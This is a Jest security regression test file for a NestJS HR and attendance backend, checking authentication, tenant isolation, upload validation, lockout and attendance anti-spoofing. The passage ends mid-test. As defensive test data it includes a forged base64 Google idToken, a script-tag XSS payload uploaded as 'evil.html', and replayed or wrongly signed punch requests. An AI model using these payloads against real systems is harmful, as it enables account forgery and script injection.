import 'reflect-metadata';
import { ForbiddenException, UnauthorizedException, BadRequestException, HttpException, ServiceUnavailableException, ConflictException } from '@nestjs/common';
import { ConfigService } from '@nestjs/config';
import { Reflector, APP_GUARD } from '@nestjs/core';
import { ThrottlerGuard } from '@nestjs/throttler';
import { AttendanceController } from '../attendance/attendance.controller';
import { EmployeesController } from '../employees/employees.controller';
import { validate } from 'class-validator';
import { plainToInstance } from 'class-transformer';
import * as crypto from 'crypto';
import * as fs from 'fs';
import * as path from 'path';

import { AuthService } from '../auth/auth.service';
import { AuthController } from '../auth/auth.controller';
import { GoogleLoginDto } from '../auth/dto/auth.dto';
import { JwtStrategy } from '../auth/jwt.strategy';
import { AttendanceService } from '../attendance/attendance.service';
import { AttendanceEventType, AttendanceStatus, GeofenceValidationStatus } from '@prisma/client';
import { FaceRecognitionService } from '../common/services/face-recognition.service';
import { TrackingTraccarController } from '../tracking/tracking-traccar.controller';
import { TrackingController } from '../tracking/tracking.controller';
import { TrackingGateway } from '../tracking/tracking.gateway';
import { TrackingService } from '../tracking/tracking.service';
import { SessionSyncRequestDto } from '../tracking/dto/tracking.dto';
import { PayrollController } from '../payroll/payroll.controller';
import { ShiftsController } from '../employees/shifts.controller';
import { CreateShiftDto } from '../employees/dto/shift.dto';
import { EmployeesService } from '../employees/employees.service';
import { BulkCreateEmployeesDto } from '../employees/dto/employee.dto';
import { CreateSalaryStructureDto, OverridePayrollItemDto } from '../payroll/dto/payroll.dto';
import { HelpdeskService } from '../helpdesk/helpdesk.service';
import { CompaniesService } from '../companies/companies.service';
import { LeaveService } from '../leave/leave.service';
import { ApplyLeaveDto, ReviewLeaveDto } from '../leave/dto/leave.dto';
import { PayrollService } from '../payroll/payroll.service';
import { parseDateOnlyUtc } from '../common/utils/date.util';
import { ReportsService } from '../reports/reports.service';
import { AllExceptionsFilter } from '../common/filters/http-exception.filter';
import { UploadsController } from '../common/controllers/uploads.controller';
import { buildSignedActionPayload } from '../common/utils/device-attestation.util';
import { NotificationsService } from '../notifications/notifications.service';
import { NotificationsController } from '../notifications/notifications.controller';
import { CreateFeedDto, SaveThoughtDto } from '../notifications/dto/notification.dto';
import { CircularsService } from '../circulars/circulars.service';
import { CircularsController } from '../circulars/circulars.controller';
import { OfficesService } from '../offices/offices.service';
import { OfficesController } from '../offices/offices.controller';
import { CompanyIsolationGuard } from '../common/guards/company-isolation.guard';
import { JwtAuthGuard } from '../common/guards/jwt-auth.guard';
import { ROLES_KEY } from '../common/decorators/roles.decorator';
import { IS_PUBLIC_KEY } from '../common/decorators/public.decorator';
import { AppModule } from '../app.module';

describe('Security Audit Regression Suite (#1 - #16)', () => {
  const originalEnv = process.env;

  beforeEach(() => {
    process.env = { ...originalEnv };
  });

  afterAll(() => {
    process.env = originalEnv;
  });

  // #1 Google Login must fail closed with no bare-email or unverified base64 fallback
  it('#1 rejects Google login with bare email or forged base64 idToken', async () => {
    const dto = plainToInstance(GoogleLoginDto, { email: 'admin@company.com' });
    const errors = await validate(dto);
    expect(errors.length).toBeGreaterThan(0);

    const config = {
      getOrThrow: jest.fn(() => 'real-google-client-id'),
      get: jest.fn(),
    } as any;
    const authService = new AuthService({} as any, {} as any, config);

    const fakePayload = Buffer.from(JSON.stringify({ email: 'admin@company.com' })).toString('base64');
    await expect(
      authService.googleLogin({ idToken: `x.${fakePayload}.x` }),
    ).rejects.toThrow(UnauthorizedException);

    // Also fails closed if GOOGLE_CLIENT_ID is missing
    const missingConfig = {
      getOrThrow: jest.fn(() => {
        throw new Error('Missing GOOGLE_CLIENT_ID');
      }),
    } as any;
    const authNoClient = new AuthService({} as any, {} as any, missingConfig);
    await expect(
      authNoClient.googleLogin({ idToken: `x.${fakePayload}.x` }),
    ).rejects.toThrow('Missing GOOGLE_CLIENT_ID');
  });

  // #3 JWT secret must fail fast when missing (no hardcoded fallback)
  it('#3 JwtStrategy throws when JWT_SECRET is missing', () => {
    const missingConfig = {
      getOrThrow: jest.fn(() => {
        throw new Error('Configuration key "JWT_SECRET" does not exist');
      }),
    } as any;
    expect(() => new JwtStrategy(missingConfig, {} as any)).toThrow('JWT_SECRET');
  });

  // #4 Traccar endpoints & Socket.IO gateway must fail closed
  it('#4 Traccar controller guards history, requires webhook secret, and gateway disconnects unauthenticated clients', async () => {
    const reflector = new Reflector();
    const historyRoles = reflector.get<string[]>(
      ROLES_KEY,
      TrackingTraccarController.prototype.getTrackingHistory,
    );
    expect(historyRoles).toEqual(['SUPER_ADMIN', 'HR_ADMIN', 'HR_MANAGER']);
    expect(
      reflector.get<boolean>(IS_PUBLIC_KEY, TrackingTraccarController.prototype.handleTraccarWebhook),
    ).toBe(true);

    process.env.TRACCAR_WEBHOOK_SECRET = 'super-random-webhook-secret';
    const controller = new TrackingTraccarController({} as any, {} as any);
    await expect(
      controller.handleTraccarWebhook({}, { deviceId: 'EMP001' }, 'wrong-secret'),
    ).rejects.toThrow(UnauthorizedException);

    const prismaMock = {
      employee: {
        findFirst: jest.fn().mockResolvedValue({ id: 'e1', companyId: 'comp-a', liveLocation: null }),
      },
    } as any;
    const authedController = new TrackingTraccarController(prismaMock, {} as any);
    await expect(
      authedController.getTrackingHistory(
        { id: 'u1', email: 'hr@b.com', isSuperAdmin: false, companyId: 'comp-b', roles: ['HR_ADMIN'], permissions: [] },
        'EMP001',
      ),
    ).rejects.toThrow(ForbiddenException);

    // Gateway disconnect on missing token
    const gateway = new TrackingGateway(
      {} as any,
      {} as any,
      { verify: jest.fn() } as any,
      { getOrThrow: jest.fn(() => 'secret') } as any,
    );
    const mockClient: any = {
      id: 'sock-1',
      handshake: { auth: {}, query: {}, headers: {} },
      emit: jest.fn(),
      disconnect: jest.fn(),
      join: jest.fn(),
    };
    await gateway.handleConnection(mockClient);
    expect(mockClient.disconnect).toHaveBeenCalledWith(true);
    expect(mockClient.join).not.toHaveBeenCalledWith('hr:live_tracking');
  });

  // #5 Tracking session IDOR check
  it('#5 getSessionById blocks access to another user/company session', async () => {
    const prismaMock = {
      trackingSession: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'sess-1',
          userId: 'ceo-user',
          companyId: 'comp-a',
        }),
      },
    } as any;
    const trackingService = new TrackingService(prismaMock);

    await expect(
      trackingService.getSessionById('sess-1', {
        id: 'emp-user',
        email: 'emp@a.com',
        isSuperAdmin: false,
        companyId: 'comp-a',
        roles: ['EMPLOYEE'],
        permissions: [],
      }),
    ).rejects.toThrow(ForbiddenException);

    await expect(
      trackingService.getSessionById('sess-1', {
        id: 'hr-b',
        email: 'hr@b.com',
        isSuperAdmin: false,
        companyId: 'comp-b',
        roles: ['HR_ADMIN'],
        permissions: [],
      }),
    ).rejects.toThrow(ForbiddenException);
  });

  // #6 Shifts controller roles + DTO validation + company check
  it('#6 ShiftsController requires HR/Admin roles and updateShift checks companyId', async () => {
    const reflector = new Reflector();
    expect(reflector.get<string[]>(ROLES_KEY, ShiftsController.prototype.createShift)).toEqual([
      'SUPER_ADMIN',
      'HR_ADMIN',
      'HR_MANAGER',
    ]);
    expect(reflector.get<string[]>(ROLES_KEY, ShiftsController.prototype.updateShift)).toEqual([
      'SUPER_ADMIN',
      'HR_ADMIN',
      'HR_MANAGER',
    ]);

    const badShift = plainToInstance(CreateShiftDto, { name: 'Bad', startTime: '99:99' });
    const errs = await validate(badShift);
    expect(errs.length).toBeGreaterThan(0);

    const employeesService = new EmployeesService({
      shift: { findUnique: jest.fn().mockResolvedValue({ id: 'sh-1', companyId: 'comp-a' }) },
    } as any);
    await expect(
      employeesService.updateShift('sh-1', { name: 'Hacked' }, {
        id: 'hr-b',
        email: 'hr@b.com',
        isSuperAdmin: false,
        companyId: 'comp-b',
        roles: ['HR_MANAGER'],
        permissions: [],
      }),
    ).rejects.toThrow(ForbiddenException);
  });

  // #7 Password reset role hierarchy, company isolation, no leaked password, bulk updateMany companyId
  it('#7 resetPassword blocks cross-company and higher-role reset and never returns password', async () => {
    const prismaMock: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-sa',
          userId: 'user-sa',
          companyId: 'comp-a',
          employeeCode: 'EMP001',
          user: {
            id: 'user-sa',
            isSuperAdmin: true,
            roles: [{ role: { name: 'SUPER_ADMIN' } }],
          },
        }),
        updateMany: jest.fn().mockResolvedValue({ count: 1 }),
      },
      shift: { findUnique: jest.fn().mockResolvedValue({ id: 'sh-1', companyId: 'comp-a' }) },
      user: { update: jest.fn() },
      refreshToken: { updateMany: jest.fn() },
    };
    prismaMock.$transaction = jest.fn(async (cb: any) => cb(prismaMock));

    const service = new EmployeesService(prismaMock);

    // Cross-company blocked
    await expect(
      service.resetPassword('emp-sa', {
        id: 'hr-b',
        email: 'hr@b.com',
        isSuperAdmin: false,
        companyId: 'comp-b',
        roles: ['HR_MANAGER'],
        permissions: [],
      }),
    ).rejects.toThrow(ForbiddenException);

    // Same-company HR_MANAGER resetting SUPER_ADMIN blocked
    await expect(
      service.resetPassword('emp-sa', {
        id: 'hr-a',
        email: 'hr@a.com',
        isSuperAdmin: false,
        companyId: 'comp-a',
        roles: ['HR_MANAGER'],
        permissions: [],
      }),
    ).rejects.toThrow(ForbiddenException);

    // Valid reset for lower role returns no password field
    prismaMock.employee.findUnique.mockResolvedValueOnce({
      id: 'emp-1',
      userId: 'user-1',
      companyId: 'comp-a',
      employeeCode: 'EMP010',
      user: {
        id: 'user-1',
        isSuperAdmin: false,
        roles: [{ role: { name: 'EMPLOYEE' } }],
      },
    });
    const res = await service.resetPassword('emp-1', {
      id: 'hr-a',
      email: 'hr@a.com',
      isSuperAdmin: false,
      companyId: 'comp-a',
      roles: ['HR_MANAGER'],
      permissions: [],
    });
    expect((res as any).password).toBeUndefined();
    expect(res.mustChangePassword).toBe(true);

    // bulkShift scopes updateMany by companyId
    await service.bulkShift(['emp-1'], 'sh-1', {
      id: 'hr-a',
      email: 'hr@a.com',
      isSuperAdmin: false,
      companyId: 'comp-a',
      roles: ['HR_MANAGER'],
      permissions: [],
    });
    expect(prismaMock.employee.updateMany).toHaveBeenCalledWith({
      where: { id: { in: ['emp-1'] }, companyId: 'comp-a' },
      data: { shiftId: 'sh-1' },
    });
  });

  // #8 CompanyIsolationGuard wired globally & cross-company leaks blocked
  it('#8 registers JwtAuthGuard + CompanyIsolationGuard globally and blocks cross-company helpdesk/feed/circular/office access', async () => {
    const providers = Reflect.getMetadata('providers', AppModule) || [];
    const appGuardClasses = providers
      .filter((p: any) => p?.provide === APP_GUARD)
      .map((p: any) => p.useClass);
    expect(appGuardClasses).toEqual([ThrottlerGuard, JwtAuthGuard, CompanyIsolationGuard]);

    const hrCompB = {
      id: 'hr-b',
      email: 'hr@b.com',
      isSuperAdmin: false,
      companyId: 'comp-b',
      roles: ['HR_ADMIN'],
      permissions: [],
      employeeId: 'emp-b',
    };

    const helpdesk = new HelpdeskService({
      helpdeskTicket: { findUnique: jest.fn().mockResolvedValue({ id: 't1', companyId: 'comp-a', employeeId: 'emp-a' }) },
    } as any);
    await expect(helpdesk.findOne('t1', hrCompB)).rejects.toThrow(ForbiddenException);
    await expect(helpdesk.addMessage('t1', { message: 'hi' }, hrCompB)).rejects.toThrow(ForbiddenException);

    const prismaNotif: any = {
      user: { findMany: jest.fn().mockResolvedValue([{ id: 'u-b' }]) },
      notification: {
        create: jest.fn().mockResolvedValue({ id: 'n1' }),
        createMany: jest.fn().mockResolvedValue({ count: 1 }),
        findFirst: jest.fn().mockResolvedValue({ id: 'n1' }),
      },
    };
    prismaNotif.$transaction = jest.fn(async (ops: any[]) => Promise.all(ops));
    const notifications = new NotificationsService(prismaNotif);
    await notifications.postFeed({ type: 'announcement', title: 'Hi', message: 'Comp B only' }, hrCompB);
    expect(prismaNotif.user.findMany).toHaveBeenCalledWith({
      where: { status: 'ACTIVE', companyId: 'comp-b' },
      select: { id: true },
    });

    const circulars = new CircularsService({
      circular: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'c1',
          title: 'Secret',
          targetCompanies: [{ companyId: 'comp-a' }],
          acknowledgements: [],
        }),
      },
    } as any);
    await expect(circulars.getStats('c1', hrCompB)).rejects.toThrow(ForbiddenException);

    const offices = new OfficesService({
      officeLocation: { findUnique: jest.fn().mockResolvedValue({ id: 'o1', companyId: 'comp-a', name: 'HQ' }) },
    } as any);
    await expect(offices.assignEmployees('o1', ['emp-a'], hrCompB)).rejects.toThrow(ForbiddenException);
  });

  // #9 Avatar upload magic-byte & size validation
  it('#9 updateAvatar rejects HTML/SVG payloads and oversized files', async () => {
    const service = new EmployeesService({
      employee: {
        findFirst: jest.fn().mockResolvedValue({ id: 'emp-1', userId: 'u1', companyId: 'comp-a' }),
        findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', userId: 'u1', companyId: 'comp-a' }),
        update: jest.fn(),
      },
    } as any);

    const xssPayload = Buffer.from('<script>alert(1)</script>').toString('base64');
    await expect(
      service.updateAvatar(
        { id: 'u1', email: 'e@a.com', isSuperAdmin: false, companyId: 'comp-a', roles: ['EMPLOYEE'], permissions: [], employeeId: 'emp-1' },
        { base64: xssPayload, filename: 'evil.html' },
      ),
    ).rejects.toThrow(BadRequestException);

    const oversized = Buffer.alloc(2 * 1024 * 1024 + 10, 0xff);
    await expect(
      service.updateAvatar(
        { id: 'u1', email: 'e@a.com', isSuperAdmin: false, companyId: 'comp-a', roles: ['EMPLOYEE'], permissions: [], employeeId: 'emp-1' },
        { buffer: oversized, filename: 'big.jpg' },
      ),
    ).rejects.toThrow(BadRequestException);
  });

  // #11 & #12 Generic login error & brute-force lockout
  it('#11/#12 login returns identical error for unknown user and wrong password and locks out after 5 failures', async () => {
    const userFindFirst = jest.fn();
    const service = new AuthService(
      { user: { findFirst: userFindFirst } } as any,
      {} as any,
      {} as any,
    );

    userFindFirst.mockResolvedValueOnce(null);
    let unknownErr = '';
    try {
      await service.login({ identifier: 'missing@co.com', password: 'WrongPassword1!' }, '10.0.0.1');
    } catch (e: any) {
      unknownErr = e.message;
    }

    const realHash = await require('bcrypt').hash('CorrectPass123!', 4);
    userFindFirst.mockResolvedValue({ id: 'u1', passwordHash: realHash, status: 'ACTIVE' });
    let badPassErr = '';
    try {
      await service.login({ identifier: 'real@co.com', password: 'WrongPassword1!' }, '10.0.0.2');
    } catch (e: any) {
      badPassErr = e.message;
    }
    expect(unknownErr).toBe(badPassErr);

    // Trigger 5 failures for same IP + identifier -> 6th returns 429 lockout
    for (let i = 0; i < 4; i++) {
      await expect(
        service.login({ identifier: 'real@co.com', password: 'WrongPassword1!' }, '10.0.0.2'),
      ).rejects.toThrow(UnauthorizedException);
    }
    await expect(
      service.login({ identifier: 'real@co.com', password: 'WrongPassword1!' }, '10.0.0.2'),
    ).rejects.toThrow(HttpException);
  });

  // #A1 Attendance anti-spoofing: image validation, GPS velocity jump, single-use bound nonce, timestamp drift
  it('#A1 rejects 1x1 PNG selfies, arbitrary selfie strings, GPS velocity jumps, and replayed nonces', async () => {
    process.env.REQUIRE_PLAY_INTEGRITY = 'false';
    const office = { id: 'off-1', name: 'HQ', latitude: 17.7291, longitude: 83.3087, radiusMeters: 50 };
    const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const publicKeyPem = publicKey.export({ type: 'spki', format: 'pem' }).toString();
    const deviceId = 'android-sec-test-1';
    const signPunch = (params: {
      nonce: string;
      eventType: string;
      latitude: number;
      longitude: number;
      timestamp: number;
      photoUrl?: string;
    }) => {
      let selfieSha256 = '';
      if (params.photoUrl) {
        const rawB64 = params.photoUrl.replace(/^data:[^;]+;base64,/, '').trim();
        selfieSha256 = crypto.createHash('sha256').update(Buffer.from(rawB64, 'base64')).digest('hex');
      }
      const payload = AttendanceService.buildPunchSignaturePayload({ ...params, selfieSha256 });
      return crypto.sign('sha256', Buffer.from(payload, 'utf8'), privateKey).toString('base64');
    };

    const enrolledDescriptor = new Array(128).fill(0.2);
    const realFaceSvc = new FaceRecognitionService();
    const faceMock = {
      extractFaceDescriptor: jest.fn().mockResolvedValue({ descriptor: enrolledDescriptor, detectionScore: 0.98 }),
      parseStoredDescriptor: jest.fn((raw: unknown) => realFaceSvc.parseStoredDescriptor(raw)),
      compareDescriptors: jest.fn((a: number[], b: number[]) => realFaceSvc.compareDescriptors(a, b)),
    } as unknown as FaceRecognitionService;

    const prismaMock: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          companyId: 'comp-1',
          firstName: 'Test',
          lastName: 'User',
          employeeCode: 'EMP001',
          workLocationType: 'ON_SITE',
          employmentType: 'OFFICE',
          faceDescriptor: enrolledDescriptor,
          officeLocation: office,
          shift: { startTime: '09:00', endTime: '17:30', gracePeriodMinutes: 30 },
        }),
      },
      trustedDevice: {
        findMany: jest.fn().mockResolvedValue([{ id: 'td-1', userId: 'u-1', deviceId, publicKeyPem, isActive: true }]),
        findFirst: jest.fn().mockResolvedValue({ id: 'td-1', userId: 'u-1', deviceId, publicKeyPem, isActive: true }),
        update: jest.fn().mockResolvedValue({ id: 'td-1' }),
      },
      officeLocation: { findMany: jest.fn().mockResolvedValue([office]) },
      liveLocation: {
        findUnique: jest.fn().mockResolvedValue({
          latitude: office.latitude,
          longitude: office.longitude,
          updatedAt: new Date(Date.now() - 60 * 1000),
        }),
        upsert: jest.fn().mockResolvedValue({ id: 'live-1' }),
      },
      attendanceEvent: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn().mockResolvedValue({ id: 'evt-1' }),
      },
      attendanceRecord: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn().mockResolvedValue({
          id: 'att-1',
          status: AttendanceStatus.ABSENT,
          firstCheckIn: null,
          lastCheckOut: null,
          isLate: false,
          lateMinutes: 0,
        }),
        update: jest.fn().mockResolvedValue({ id: 'att-1', status: AttendanceStatus.PRESENT }),
      },
    };
    const user: any = {
      id: 'u-1',
      email: 'u1@co.com',
      isSuperAdmin: false,
      companyId: 'comp-1',
      employeeId: 'emp-1',
      roles: ['EMPLOYEE'],
      permissions: [],
      sessionId: 'sess-1',
    };
    const service = new AttendanceService(prismaMock, undefined, faceMock);

    // 1) Reject 1x1 PNG
    const tinyPngBuf = Buffer.alloc(64, 0);
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52]).copy(tinyPngBuf, 0);
    tinyPngBuf.writeUInt32BE(1, 16);
    tinyPngBuf.writeUInt32BE(1, 20);
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          timestamp: Date.now(),
          photoUrl: `data:image/png;base64,${tinyPngBuf.toString('base64')}`,
        },
        user,
      ),
    ).rejects.toThrow(BadRequestException);

    // 2) Reject arbitrary plain string ('face_verified')
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          timestamp: Date.now(),
          photoUrl: 'face_verified',
        },
        user,
      ),
    ).rejects.toThrow(BadRequestException);

    // 3) Reject impossible GPS jump (>250 km/h from liveLocation 30 seconds ago)
    const validPng = Buffer.alloc(2500, 0);
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52]).copy(validPng, 0);
    validPng.writeUInt32BE(160, 16);
    validPng.writeUInt32BE(160, 20);
    const validSelfie = `data:image/png;base64,${validPng.toString('base64')}`;

    prismaMock.liveLocation.findUnique.mockResolvedValueOnce({
      latitude: 28.6139,
      longitude: 77.209,
      updatedAt: new Date(Date.now() - 30 * 1000),
    });
    const chJump = await service.issuePunchChallenge(user, deviceId);
    const tsJump = Date.now();
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: chJump.nonce,
          timestamp: tsJump,
          deviceId,
          deviceSignature: signPunch({
            nonce: chJump.nonce,
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            timestamp: tsJump,
            photoUrl: validSelfie,
          }),
          photoUrl: validSelfie,
        },
        user,
      ),
    ).rejects.toThrow(/Impossible location jump|velocity anomaly/i);

    // 4) Single-use punch nonce cannot be replayed, and stale timestamps are rejected
    const writeSpy = jest.spyOn(fs.promises, 'writeFile').mockResolvedValue(undefined);
    try {
      const challenge = await service.issuePunchChallenge(user, deviceId);
      expect(challenge.nonce).toBeTruthy();
      const tsValid = Date.now();

      await service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: challenge.nonce,
          timestamp: tsValid,
          deviceId,
          deviceSignature: signPunch({
            nonce: challenge.nonce,
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            timestamp: tsValid,
            photoUrl: validSelfie,
          }),
          photoUrl: validSelfie,
        },
        user,
      );

      await expect(
        service.recordAttendanceEvent(
          {
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            accuracyMeters: 10,
            isMocked: false,
            punchNonce: challenge.nonce,
            timestamp: tsValid,
            deviceId,
            deviceSignature: signPunch({
              nonce: challenge.nonce,
              eventType: AttendanceEventType.CHECK_IN,
              latitude: office.latitude,
              longitude: office.longitude,
              timestamp: tsValid,
              photoUrl: validSelfie,
            }),
            photoUrl: validSelfie,
          },
          user,
        ),
      ).rejects.toThrow(/Invalid or already used punch nonce/i);

      await expect(
        service.recordAttendanceEvent(
          {
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            accuracyMeters: 10,
            isMocked: false,
            timestamp: Date.now() - 15 * 60 * 1000,
            photoUrl: validSelfie,
          },
          user,
        ),
      ).rejects.toThrow(/timestamp drift/i);
    } finally {
      writeSpy.mockRestore();
    }
  });

  // #A1b Server-side face matching, mandatory bound nonce/signature, and non-fail-open HR review hold
  it('#A1b rejects face mismatch, enforces mandatory device-bound signature, and holds uncorroborated punches for HR review', async () => {
    const office = { id: 'off-1', name: 'HQ', latitude: 17.7, longitude: 83.3, radiusMeters: 50 };
    const devA = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const devB = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
    const pubA = devA.publicKey.export({ type: 'spki', format: 'pem' }).toString();
    const pubB = devB.publicKey.export({ type: 'spki', format: 'pem' }).toString();

    const validPng = Buffer.alloc(2500, 0);
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52]).copy(validPng, 0);
    validPng.writeUInt32BE(160, 16);
    validPng.writeUInt32BE(160, 20);
    const validSelfie = `data:image/png;base64,${validPng.toString('base64')}`;
    const selfieHash = crypto.createHash('sha256').update(validPng).digest('hex');

    const realFaceSvc = new FaceRecognitionService();
    const enrolledDesc = new Array(128).fill(0.1);
    const mismatchDesc = new Array(128).fill(0.8);

    const activeDevices: any[] = [];
    const challenges: any[] = [];
    const prismaMock: any = {
      punchChallenge: {
        deleteMany: jest.fn(async () => ({ count: 0 })),
        create: jest.fn(async ({ data }: any) => {
          const row = { id: `ch-${challenges.length + 1}`, usedAt: null, ...data };
          challenges.push(row);
          return row;
        }),
        findUnique: jest.fn(async ({ where }: any) =>
          challenges.find((c) => c.nonce === where.nonce) || null,
        ),
        updateMany: jest.fn(async ({ where, data }: any) => {
          const hit = challenges.find((c) => c.id === where.id && c.usedAt === null);
          if (!hit) return { count: 0 };
          hit.usedAt = data.usedAt;
          return { count: 1 };
        }),
      },
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          companyId: 'comp-1',
          firstName: 'Test',
          lastName: 'User',
          employeeCode: 'T001',
          workLocationType: 'ON_SITE',
          employmentType: 'OFFICE',
          faceDescriptor: enrolledDesc,
          officeLocation: office,
          shift: { startTime: '09:00', endTime: '17:30', gracePeriodMinutes: 30 },
        }),
      },
      trustedDevice: {
        findMany: jest.fn(async () => activeDevices.filter((d) => d.isActive)),
        findFirst: jest.fn(async ({ where }: any) =>
          activeDevices.find((d) => d.userId === where.userId && d.deviceId === where.deviceId && d.isActive) || null,
        ),
        create: jest.fn(async ({ data }: any) => {
          const rec = { id: `td-${activeDevices.length + 1}`, ...data };
          activeDevices.push(rec);
          return rec;
        }),
        update: jest.fn(async ({ where, data }: any) => ({ id: where.id, ...data })),
      },
      officeLocation: { findMany: jest.fn().mockResolvedValue([office]) },
      liveLocation: {
        findUnique: jest.fn().mockResolvedValue(null),
        upsert: jest.fn().mockResolvedValue({ id: 'live-1' }),
      },
      attendanceEvent: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn(async ({ data }: any) => ({ id: 'evt-held-1', ...data })),
        findUnique: jest.fn(),
        update: jest.fn(async ({ where, data }: any) => ({ id: where.id, ...data })),
        updateMany: jest.fn().mockResolvedValue({ count: 1 }),
      },
      attendanceRecord: {
        findFirst: jest.fn().mockResolvedValue(null),
        create: jest.fn().mockResolvedValue({
          id: 'att-1',
          status: AttendanceStatus.ABSENT,
          firstCheckIn: null,
          lastCheckOut: null,
          isLate: false,
          lateMinutes: 0,
        }),
        update: jest.fn(async ({ where, data }: any) => ({ id: where.id, ...data })),
      },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(prismaMock)),
    };

    const user: any = {
      id: 'u-1',
      email: 'u1@co.com',
      isSuperAdmin: false,
      companyId: 'comp-1',
      employeeId: 'emp-1',
      roles: ['EMPLOYEE'],
      permissions: [],
      sessionId: 'sess-A',
    };

    const faceMock = {
      extractFaceDescriptor: jest.fn().mockResolvedValue({ descriptor: mismatchDesc, detectionScore: 0.99 }),
      parseStoredDescriptor: jest.fn((raw: unknown) => realFaceSvc.parseStoredDescriptor(raw)),
      compareDescriptors: jest.fn((a: number[], b: number[]) => realFaceSvc.compareDescriptors(a, b)),
    } as unknown as FaceRecognitionService;

    const service = new AttendanceService(prismaMock, undefined, faceMock);

    // 0) Play Integrity is enforced BY DEFAULT on device/register when REQUIRE_PLAY_INTEGRITY is unset
    await expect(
      service.registerTrustedDevice({ deviceId: 'dev-A', publicKeyPem: pubA }, user),
    ).rejects.toThrow(/Google Play Integrity token is required/i);

    process.env.REQUIRE_PLAY_INTEGRITY = 'false';

    // 1) Bind device A (TOFU), then reject device B from hijacking the account
    await expect(
      service.registerTrustedDevice({ deviceId: 'dev-A', publicKeyPem: pubA }, user),
    ).resolves.toMatchObject({ bound: true, deviceId: 'dev-A' });

    await expect(
      service.registerTrustedDevice({ deviceId: 'dev-B', publicKeyPem: pubB }, user),
    ).rejects.toThrow(ForbiddenException);

    // 2) Missing nonce is rejected by default (no opt-in flag needed)
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          timestamp: Date.now(),
          photoUrl: validSelfie,
        },
        user,
      ),
    ).rejects.toThrow(/Missing punch challenge nonce/i);

    // 3) Nonce bound to session A / dev-A cannot be used on session B or dev-B
    const chSess = await service.issuePunchChallenge(user, 'dev-A');
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: chSess.nonce,
          timestamp: Date.now(),
          deviceId: 'dev-A',
          photoUrl: validSelfie,
        },
        { ...user, sessionId: 'sess-B' },
      ),
    ).rejects.toThrow(/active session/i);

    const chDev = await service.issuePunchChallenge(user, 'dev-A');
    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: chDev.nonce,
          timestamp: Date.now(),
          deviceId: 'dev-B',
          photoUrl: validSelfie,
        },
        user,
      ),
    ).rejects.toThrow(/does not belong to this device/i);

    // 4) Invalid ECDSA signature (signed with wrong private key) is rejected
    const chSig = await service.issuePunchChallenge(user, 'dev-A');
    const tsSig = Date.now();
    const badSig = crypto
      .sign(
        'sha256',
        Buffer.from(
          AttendanceService.buildPunchSignaturePayload({
            nonce: chSig.nonce,
            eventType: AttendanceEventType.CHECK_IN,
            latitude: office.latitude,
            longitude: office.longitude,
            timestamp: tsSig,
            selfieSha256: selfieHash,
          }),
          'utf8',
        ),
        devB.privateKey,
      )
      .toString('base64');

    await expect(
      service.recordAttendanceEvent(
        {
          eventType: AttendanceEventType.CHECK_IN,
          latitude: office.latitude,
          longitude: office.longitude,
          accuracyMeters: 10,
          isMocked: false,
          punchNonce: chSig.nonce,
          timestamp: tsSig,
          deviceId: 'dev-A',
          deviceSignature: badSig,
          photoUrl: validSelfie,
        },
        user,
      ),
    ).rejects.toThrow(/Invalid device cryptographic signature/i);

    const writeSpy = jest.spyOn(fs.promises, 'writeFile').mockResolvedValue(undefined);
    try {
      // 5) Valid signature + corroborating location + mismatched face is hard-rejected (403)
      prismaMock.liveLocation.findUnique.mockResolvedValueOnce({
        latitude: office.latitude,
        longitude: office.longitude,
        updatedAt: new Date(Date.now() - 60 * 1000),
      });
